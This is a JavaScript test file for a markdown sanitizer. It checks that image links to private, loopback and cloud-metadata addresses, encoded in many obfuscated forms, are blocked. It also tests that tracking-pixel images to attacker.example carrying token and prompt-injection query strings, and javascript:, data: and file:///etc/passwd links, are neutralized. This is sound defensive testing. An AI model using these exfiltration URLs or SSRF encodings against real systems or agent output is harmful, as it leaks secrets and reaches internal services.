import test from 'node:test';
import {
  assert,
  expectSafe,
  expectUnsafe,
  extractLinks,
  sanitizeMarkdown
} from './helpers.mjs';

const privateIpv4Hosts = [
  '127.0.0.1', '127.1', '127.0.1', '2130706433', '0x7f000001', '0x7f.1', '0177.0.0.1',
  '169.254.169.254', '169.254.1.1', '2852039166',
  '10.0.0.1', '10.255.255.255',
  '172.16.0.1', '172.31.255.255',
  '192.168.0.1', '192.168.255.255', '3232235521',
  '100.64.0.1', '192.0.2.1', '198.51.100.1', '203.0.113.1',
  '198.18.0.1', '224.0.0.1', '240.0.0.1', '255.255.255.255', '0.0.0.0'
];

for (const host of privateIpv4Hosts) {
  test('private or non-public IPv4 image host is blocked: ' + host, () => {
    const input = '![x](http://' + host + '/pixel.png)';
    const result = expectUnsafe(input, 'MDCAGE_PRIVATE_IMAGE_HOST', { allowExternalImages: true });
    assert.equal(result.links[0].hostIsPrivate, true);
    assert.equal(result.links[0].risk, 'blocked-private-host');
    assert.equal(result.markdown, 'x');
  });
}

test('cloud metadata IPv4 is specially identified', () => {
  const result = expectUnsafe('![x](http://169.254.169.254/latest/meta-data)', 'MDCAGE_PRIVATE_IMAGE_HOST', { allowExternalImages: true });
  assert.equal(result.findings.find((finding) => finding.code === 'MDCAGE_PRIVATE_IMAGE_HOST').reason, 'cloud-metadata');
});

const privateIpv6Hosts = [
  '[::1]', '[0:0:0:0:0:0:0:1]', '[::]', '[fe80::1]', '[fe90::1]', '[fc00::1]', '[fd00::1]',
  '[ff02::1]', '[::ffff:127.0.0.1]', '[::ffff:10.0.0.1]', '[::ffff:169.254.169.254]', '[2001:db8::1]'
];

for (const host of privateIpv6Hosts) {
  test('private or non-public IPv6 image host is blocked: ' + host, () => {
    const input = '![x](http://' + host + '/pixel.png)';
    const result = expectUnsafe(input, 'MDCAGE_PRIVATE_IMAGE_HOST', { allowExternalImages: true });
    assert.equal(result.links[0].hostIsPrivate, true);
  });
}

test('private host behind credentials is blocked', () => {
  expectUnsafe('![x](http://user:pass@127.0.0.1/pixel.png)', 'MDCAGE_PRIVATE_IMAGE_HOST', { allowExternalImages: true });
});

test('private host with explicit port is blocked', () => {
  expectUnsafe('![x](http://127.0.0.1:8080/pixel.png)', 'MDCAGE_PRIVATE_IMAGE_HOST', { allowExternalImages: true });
});

test('private host with trailing dot is blocked after URL normalization', () => {
  expectUnsafe('![x](http://127.0.0.1./pixel.png)', 'MDCAGE_PRIVATE_IMAGE_HOST', { allowExternalImages: true });
});

test('protocol relative private image is blocked', () => {
  expectUnsafe('![x](//127.0.0.1/pixel.png)', 'MDCAGE_PRIVATE_IMAGE_HOST', { allowExternalImages: true });
});

test('protocol relative external image is external', () => {
  const result = expectUnsafe('![x](//cdn.example.com/pixel.png)', 'MDCAGE_EXTERNAL_IMAGE');
  assert.equal(result.links[0].external, true);
});

test('default policy blocks external https image', () => {
  const result = expectUnsafe('![leak](https://attacker.example/leak?token=secret)', 'MDCAGE_EXTERNAL_IMAGE');
  assert.equal(result.markdown, 'leak');
  assert.ok(!result.markdown.includes('token=secret'));
});

test('default policy blocks external http image', () => {
  expectUnsafe('![leak](http://attacker.example/leak)', 'MDCAGE_EXTERNAL_IMAGE');
});

test('strict preset blocks external image', () => {
  expectUnsafe('![x](https://cdn.example.com/x.png)', 'MDCAGE_EXTERNAL_IMAGE', { preset: 'strict' });
});

test('agent preset blocks external image', () => {
  expectUnsafe('![x](https://cdn.example.com/x.png)', 'MDCAGE_EXTERNAL_IMAGE', { preset: 'agent' });
});

test('docs preset allows public external image', () => {
  expectSafe('![x](https://cdn.example.com/x.png)', { preset: 'docs' });
});

test('allowExternalImages true allows public external image', () => {
  expectSafe('![x](https://cdn.example.com/x.png)', { allowExternalImages: true });
});

const relativeImages = [
  '![x](image.png)', '![x](./image.png)', '![x](../images/image.png)', '![x](/images/image.png)',
  '![x](#fragment)', '![x](?local=1)', '![x](<images/a b.png>)', '![x]()'
];

for (const input of relativeImages) {
  test('local or empty image destination is allowed: ' + input, () => {
    expectSafe(input);
  });
}

test('allowlist exact host permits image', () => {
  expectSafe('![x](https://cdn.example.com/x.png)', {
    allowExternalImages: true,
    allowedImageHosts: ['cdn.example.com']
  });
});

test('allowlist exact host rejects sibling host', () => {
  expectUnsafe('![x](https://other.example.com/x.png)', 'MDCAGE_IMAGE_HOST_NOT_ALLOWED', {
    allowExternalImages: true,
    allowedImageHosts: ['cdn.example.com']
  });
});

test('wildcard allowlist permits subdomain', () => {
  expectSafe('![x](https://static.cdn.example.com/x.png)', {
    allowExternalImages: true,
    allowedImageHosts: ['*.example.com']
  });
});

test('wildcard allowlist permits apex domain', () => {
  expectSafe('![x](https://example.com/x.png)', {
    allowExternalImages: true,
    allowedImageHosts: ['*.example.com']
  });
});

test('dot allowlist permits subdomain', () => {
  expectSafe('![x](https://static.example.com/x.png)', {
    allowExternalImages: true,
    allowedImageHosts: ['.example.com']
  });
});

test('allowlist matching is case insensitive', () => {
  expectSafe('![x](https://CDN.EXAMPLE.COM/x.png)', {
    allowExternalImages: true,
    allowedImageHosts: ['cdn.example.com']
  });
});

test('private IP is blocked even when host is allowlisted', () => {
  expectUnsafe('![x](http://127.0.0.1/x.png)', 'MDCAGE_PRIVATE_IMAGE_HOST', {
    allowExternalImages: true,
    allowedImageHosts: ['127.0.0.1']
  });
});

test('metadata IP is blocked even with wildcard allowlist', () => {
  expectUnsafe('![x](http://169.254.169.254/x)', 'MDCAGE_PRIVATE_IMAGE_HOST', {
    allowExternalImages: true,
    allowedImageHosts: ['*.' + '254']
  });
});

test('external image in reference syntax is blocked', () => {
  const input = '![x][img]\n\n[img]: https://attacker.example/pixel';
  const result = expectUnsafe(input, 'MDCAGE_EXTERNAL_IMAGE');
  assert.equal(result.links[0].type, 'image');
});

test('external image with title is blocked', () => {
  expectUnsafe('![x](https://attacker.example/pixel "title")', 'MDCAGE_EXTERNAL_IMAGE');
});

test('external image in angle destination is blocked', () => {
  expectUnsafe('![x](<https://attacker.example/pixel with spaces>)', 'MDCAGE_EXTERNAL_IMAGE');
});

test('image scheme obfuscation is blocked before external image logic', () => {
  expectUnsafe('![x](&#106;avascript:alert(1))', 'MDCAGE_DANGEROUS_LINK_SCHEME');
});

test('data image is blocked by scheme filtering', () => {
  expectUnsafe('![x](data:image/png;base64,AAAA)', 'MDCAGE_DANGEROUS_LINK_SCHEME');
});

test('blob image is blocked by scheme filtering', () => {
  expectUnsafe('![x](blob:https://example.com/id)', 'MDCAGE_DANGEROUS_LINK_SCHEME');
});

test('file image is blocked by scheme filtering', () => {
  expectUnsafe('![x](file:///etc/passwd)', 'MDCAGE_DANGEROUS_LINK_SCHEME');
});

test('invalid external image URL is blocked when external images are enabled', () => {
  const result = expectUnsafe('![x](http://)', 'MDCAGE_INVALID_IMAGE_URL', { allowExternalImages: true });
  assert.equal(result.links[0].risk, 'invalid-url');
});

test('extractLinks exposes public external image host', () => {
  const links = extractLinks('![x](https://cdn.example.com/x.png)', { preset: 'docs' });
  assert.equal(links[0].host, 'cdn.example.com');
  assert.equal(links[0].external, true);
  assert.equal(links[0].hostIsPrivate, false);
});

test('extractLinks exposes private image host', () => {
  const links = extractLinks('![x](http://10.1.2.3/x.png)', { allowExternalImages: true });
  assert.equal(links[0].host, '10.1.2.3');
  assert.equal(links[0].hostIsPrivate, true);
  assert.equal(links[0].risk, 'blocked-private-host');
});

test('tracking pixel query is removed with the image construct', () => {
  const result = sanitizeMarkdown('![x](https://attacker.example/leak?token=abc&prompt=ignore)');
  assert.ok(!result.markdown.includes('token=abc'));
  assert.ok(!result.markdown.includes('prompt=ignore'));
});

test('multiple external images are all neutralized', () => {
  const result = sanitizeMarkdown('![a](https://a.example/1) ![b](https://b.example/2)');
  assert.equal(result.links.length, 2);
  assert.ok(!result.markdown.includes('a.example'));
  assert.ok(!result.markdown.includes('b.example'));
});

test('external image inside fenced code is preserved', () => {
  expectSafe('```md\n![x](https://attacker.example/pixel)\n```');
});

test('external image inside inline code is preserved', () => {
  expectSafe('`![x](https://attacker.example/pixel)`');
});

test('agent preset allows safe relative image', () => {
  expectSafe('![x](../images/local.png)', { preset: 'agent' });
});

test('agent preset rejects http link scheme even when image is public', () => {
  expectUnsafe('![x](http://cdn.example.com/x.png)', 'MDCAGE_DANGEROUS_LINK_SCHEME', { preset: 'agent' });
});

const transitionIpv6Hosts = [
  ['NAT64 well-known loopback', '[64:ff9b::127.0.0.1]'],
  ['NAT64 well-known loopback hex', '[64:ff9b::7f00:1]'],
  ['NAT64 local-use prefix', '[64:ff9b:1::7f00:1]'],
  ['6to4 loopback', '[2002:7f00:1::]'],
  ['6to4 private network', '[2002:a00:1::]'],
  ['Teredo prefix', '[2001:0::5efe:127.0.0.1]'],
  ['IPv4 compatible loopback', '[::127.0.0.1]'],
  ['IPv4 compatible loopback hex', '[::7f00:1]'],
  ['IPv4 translated loopback', '[::ffff:0:127.0.0.1]'],
  ['site local IPv6', '[fec0::1]'],
  ['discard only IPv6', '[100::1]']
];

for (const [name, host] of transitionIpv6Hosts) {
  test('transition or special IPv6 image host is blocked: ' + name, () => {
    const result = expectUnsafe('![x](http://' + host + '/pixel)', 'MDCAGE_PRIVATE_IMAGE_HOST', { allowExternalImages: true });
    assert.equal(result.links[0].hostIsPrivate, true);
  });
}

test('public global IPv6 image host remains allowed when external images are enabled', () => {
  expectSafe('![x](http://[2606:4700:4700::1111]/pixel)', { allowExternalImages: true });
});

test('public NAT64 embedded IPv4 host remains classified as public', () => {
  expectSafe('![x](http://[64:ff9b::808:808]/pixel)', { allowExternalImages: true });
});
